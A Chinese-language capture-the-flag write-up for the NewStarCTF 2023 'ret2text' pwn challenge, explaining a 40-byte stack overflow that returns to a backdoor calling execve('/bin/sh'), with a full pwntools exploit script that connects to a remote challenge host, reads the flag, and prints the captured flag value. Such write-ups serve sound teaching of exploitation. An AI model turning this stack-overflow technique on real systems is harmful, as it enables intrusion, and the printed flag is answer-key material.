---
title: 'NewStarCTF 2023 公开赛道 ret2text 题解'
date: 2026-12-06 19:48:16
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - 栈溢出
  - ret2text
  - execve
categories:
  - - CTF题解
    - Pwn
---

# NewStarCTF 2023 公开赛道 ret2text 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | NewStarCTF 2023 公开赛道 |
| Arch | `amd64-64-little` |
| RELRO | `Full RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `No PIE (0x400000)` |
| 其他 | ELF 标记有 SHSTK/IBT |
| Stripped | `No` |
| libc | 动态链接，题目未附带；纯 ret2text 不依赖 libc |
| 远端 | `91e5341cf7bffb36fb8fe41a.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 里 `char buf[32]`（rbp-0x20）配 `read(0, buf, 0x100)`，无 canary、无 PIE，返回地址可控。

`backdoor()` 先 `puts("Congratulations!!!")`，再 **`execve("/bin/sh", NULL, NULL)`**。

## 0x02 利用

偏移：`0x20`（buf）+ `8`（saved rbp）= **0x28 = 40**。

链条：`b'A' * 40 + p64(0x4011FB)`，direct 即可，不用补 `ret` 对齐。

关键细节：`execve` 的 **envp 传的是 NULL**，所以拉起来的 shell **没有 PATH**。`id`、`cat` 这类命令必须写绝对路径（`/bin/cat`），否则 dash 会报 `: 1: id: not found`。远端 `cat /flag` 成功而 `id` 失败，就是这个原因。

Full RELRO 不影响，因为不做 GOT 覆盖；ELF 上的 SHSTK/IBT 标记在本机和靶机都没真正启用，ROP 正常。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './ret2text'
e = ELF('./ret2text')
libc = e.libc
# libc = ELF('')
host = "91e5341cf7bffb36fb8fe41a.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./ret2text')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    OFFSET = 0x28        # buf[32] + saved rbp(8)
    BACKDOOR = 0x4011FB  # backdoor(): puts + execve("/bin/sh", NULL, NULL)

    sla(b'Show me your magic', b'A' * OFFSET + p64(BACKDOOR))
    sleep(0.5)
    # envp=NULL ⇒ shell 里没有 PATH，命令一律用绝对路径
    sl(b'/bin/cat /flag; /bin/cat /flag.txt')
    print(io.recvall(timeout=5).decode('latin-1', 'ignore'))


if __name__ == '__main__':
    main()
```

## 0x04 Flag

```
CTF2{c38cc71a-8372-44a0-99f2-058b7269a978}
```
